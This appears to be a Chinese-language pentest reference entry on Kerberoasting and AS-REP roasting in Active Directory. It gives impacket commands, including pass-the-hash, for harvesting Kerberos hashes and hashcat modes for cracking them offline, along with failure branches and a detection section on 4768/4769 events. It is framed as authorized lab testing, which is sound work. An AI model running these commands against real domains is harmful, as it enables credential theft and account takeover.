# Kerberoast 与 AS-REP 枚举（R-IDN-05）

- 服务：Active Directory Kerberos 预认证与 SPN 服务票据枚举 ｜ 端口：88/udp、88/tcp、389/tcp（LDAP 查询 SPN） ｜ 动作：枚举无需预认证账户的 AS-REP、查询服务账号并请求可离线审计的 TGS-REP、按加密类型选择 hashcat 模式 ｜ 工具：`impacket-GetNPUsers`、`impacket-GetUserSPNs`、`hashcat` ｜ 适用系统与版本：Kali GNU/Linux Rolling（Impacket 0.13.1、Hashcat 7.1.2；本地隔离 MIT KDC 实测 AS-REP 枚举，未连接 AD LDAP） ｜ 前提：授权测试域或隔离实验域；AS-REP 需要目标账户允许无预认证（`DONT_REQ_PREAUTH`）；Kerberoast 需要有效域凭据、LDAP 389/636 可达且服务账号已注册 SPN；Hashcat 需 OpenCL/CUDA/HIP 运行环境，本机未安装 GPU/OpenCL 后端，未执行破解 ｜ 占位符：`<DOMAIN>`、`<REALM>`、`<USER>`、`<PASSWORD>`、`<DC_IP>`、`<USERS_FILE>`、`<ASREP_FILE>`、`<TGS_FILE>`、`<HASH_FILE>`、`<HASH>`、`<WORDLIST>` ｜ 证据状态：靶场实测

## AS-REP 枚举

`impacket-GetNPUsers <DOMAIN>/ -usersfile <USERS_FILE> -dc-ip <DC_IP> -no-pass -format hashcat -outputfile <ASREP_FILE>`
条件：已授权且 `<USERS_FILE>` 为目标域用户名列表，需要筛查无预认证账户时使用；`-no-pass` 不提交口令。
作用：对每个用户名发起 AS-REQ，收集返回的 AS-REP 并写入 hashcat 格式；本地隔离 KDC 实测输出 `$krb5asrep$18$...`（AES-256，etype 18）；etype 23 时通常为 `$krb5asrep$23$...`。
`impacket-GetNPUsers <DOMAIN>/ -usersfile <USERS_FILE> -dc-ip <DC_IP> -no-pass`
条件：只希望在控制台查看枚举结果、不落盘哈希时使用。
作用：与 `-format hashcat -outputfile` 同源请求，省略输出后逐条打印结果；终端历史可能残留敏感哈希，建议使用受控输出文件并限制权限。
`impacket-GetNPUsers <DOMAIN>/<USER>:<PASSWORD> -dc-ip <DC_IP> -request`
条件：已有有效域凭据，想以认证用户身份查询域内无预认证账户时使用。
作用：`-request` 对发现的候选请求 AS-REP；需要正确域凭据与 KDC 连通性，失败时查看 LDAP/KDC 错误。

## Kerberoast 服务票据枚举

`impacket-GetUserSPNs <DOMAIN>/<USER>:<PASSWORD> -dc-ip <DC_IP> -request`
条件：已有有效域凭据、目标域控 LDAP 可查询且授权测试服务账号 SPN 时使用；本地隔离 KDC 未部署 LDAP，出现连接拒绝属于环境缺失。
作用：通过 LDAP 查找 SPN 并请求对应 TGS-REP，`-request` 输出可直接审计的 Kerberos 哈希；无可用服务账号时输出空表。
`impacket-GetUserSPNs <DOMAIN>/<USER> -hashes :<HASH> -dc-ip <DC_IP> -request`
条件：已获得 NTLM 哈希且授权以哈希认证查询 LDAP/请求 TGS 时使用；不要把真实哈希写入脚本或版本库。
作用：使用 Pass-the-Hash 执行 GetUserSPNs；若 LDAP 拒绝或哈希格式错误，先验证 `:NTHASH` 格式与账户权限。
`impacket-GetUserSPNs <DOMAIN>/<USER>:<PASSWORD> -dc-ip <DC_IP> -outputfile <TGS_FILE> -request`
条件：需要把请求结果定向保存为文件供离线审计或合规取证时使用。
作用：`-outputfile` 将枚举与请求输出写入 `<TGS_FILE>`；文件包含 Kerberos 哈希，应加密保存并按最小权限管理。

## 加密类型与 Hashcat 模式选择

`hashcat -m 18200 <HASH_FILE> <WORDLIST>`
条件：`<HASH_FILE>` 为 Kerberos 5 AS-REP etype 23（RC4-HMAC，`$krb5asrep$23$...`），且已配置可用的 Hashcat 计算后端时使用。
作用：以 RC4 AS-REP 模式尝试恢复口令；启动前用 `hashcat -I` 检查 OpenCL/CUDA/HIP 后端，本机无后端未执行破解。
`hashcat -m 32200 <HASH_FILE> <WORDLIST>`
条件：`<HASH_FILE>` 为本机枚举得到的 `$krb5asrep$18$...`（AES-256 AS-REP）时使用；该模式来自 Hashcat `--example-hashes` 的模式定义。
作用：以 AES-256 AS-REP 模式尝试恢复口令；模式编号与 etype/哈希前缀必须匹配，否则会报无匹配或跳过。
`hashcat -m 13100 <HASH_FILE> <WORDLIST>`
条件：`<HASH_FILE>` 为 Kerberos 5 TGS-REP etype 23（`$krb5tgs$23$...`），且需要审计服务账号口令强度时使用。
作用：对 RC4 TGS-REP 哈希进行离线字典尝试；需注意 TGS-REP 可能受目标主机的 `-4769` 事件审计与速率限制关联。
`hashcat -m 19700 <HASH_FILE> <WORDLIST>`
条件：`<HASH_FILE>` 为 TGS-REP etype 18（AES-256，`$krb5tgs$18$...`）时使用；Hashcat 7.1.2 `--example-hashes` 已确认该模式存在。
作用：以 AES-256 TGS-REP 模式尝试恢复服务账号口令；先确认哈希前缀、Kerberos 5 版本与 wordlist 编码。

## 预期输出与失败分支

- AS-REP 输出为空：`<USERS_FILE>` 中账户不存在、全部要求预认证或 KDC 不可达；检查用户名格式（`domain\user`/`user@realm`）与 4768 日志。
- `$krb5asrep$18$` 或 `$krb5asrep$23$` 无法被 Hashcat 加载：模式选错或哈希被行尾空白破坏；etype 18 用 `-m 32200`，etype 23 用 `-m 18200`，不要用 John 的 `krb5asrep` 格式直接套用未匹配的 etype 18 哈希（本地 John 返回 `No hashes loaded`）。
- Hashcat 报 `clGetPlatformIDs(): CL_PLATFORM_NOT_FOUND_KHR`：主机没有 OpenCL 平台；安装并验证对应 GPU/CPU OpenCL 运行时后再运行，不能把无后端误判为哈希错误。
- GetUserSPNs 报 `Connection refused` 或 LDAP 超时：本地未部署 LDAP/域控或防火墙阻断 389/636；在目标环境中核对 `<DC_IP>`、LDAP 服务与凭据权限。
- `KRB_AP_ERR_TKT_EXPIRED`、时钟偏差或 `KDC_ERR_C_PRINCIPAL_UNKNOWN`：检查 TGT 有效期、主机时间、账户名与 realm；先修复认证再重试请求。
- TGS-REP 请求返回空或服务无 SPN：目标服务账号未注册 SPN 或未启用可委派/认证配置；以 LDAP 结果与 4769 事件为准，不要仅凭一条命令下结论。

## 对应检测观测

- 4768/4769：无预认证 AS-REQ、单用户或批量用户名的 AS-REP 请求、短时间多 SPN TGS 请求；关注失败错误码、来源主机与加密类型。
- 4769 中服务名、目标账户、票据加密类型（0x17/0x18/0x12）与异常 KVNO；结合服务账号日志和 SPN 清单判断是否 Kerberoast 枚举。
- 域控 LDAP 查询日志、`GetUserSPNs` 来源主机的 389/636 连接；Hashcat 运行主机上的 GPU/CPU 高负载与字典文件访问。
- 端点审计：Impacket 命令行、终端历史、含 `$krb5asrep$`/`$krb5tgs$` 的临时文件创建与传输；本地隔离 KDC 实测只验证请求侧，未产生 AD 域控事件。

## 来源与许可

- Impacket 0.13.1 `GetNPUsers.py`、`GetUserSPNs.py` 帮助与本地隔离 MIT KDC AS-REP 实测，2026-12-23；本地无 LDAP，Kerberoast 查询分支仅验证到连接失败。
- Hashcat 7.1.2 `--example-hashes` 模式：`13100`/`18200`/`19700`/`32200` 与 Kerberos 5 AS-REP/TGS-REP etype 17/18/23 对应关系；本机无 OpenCL 后端，未执行破解。
- 许可：Impacket MIT；Hashcat MIT；测试使用隔离实验域，未连接外部活动目录。
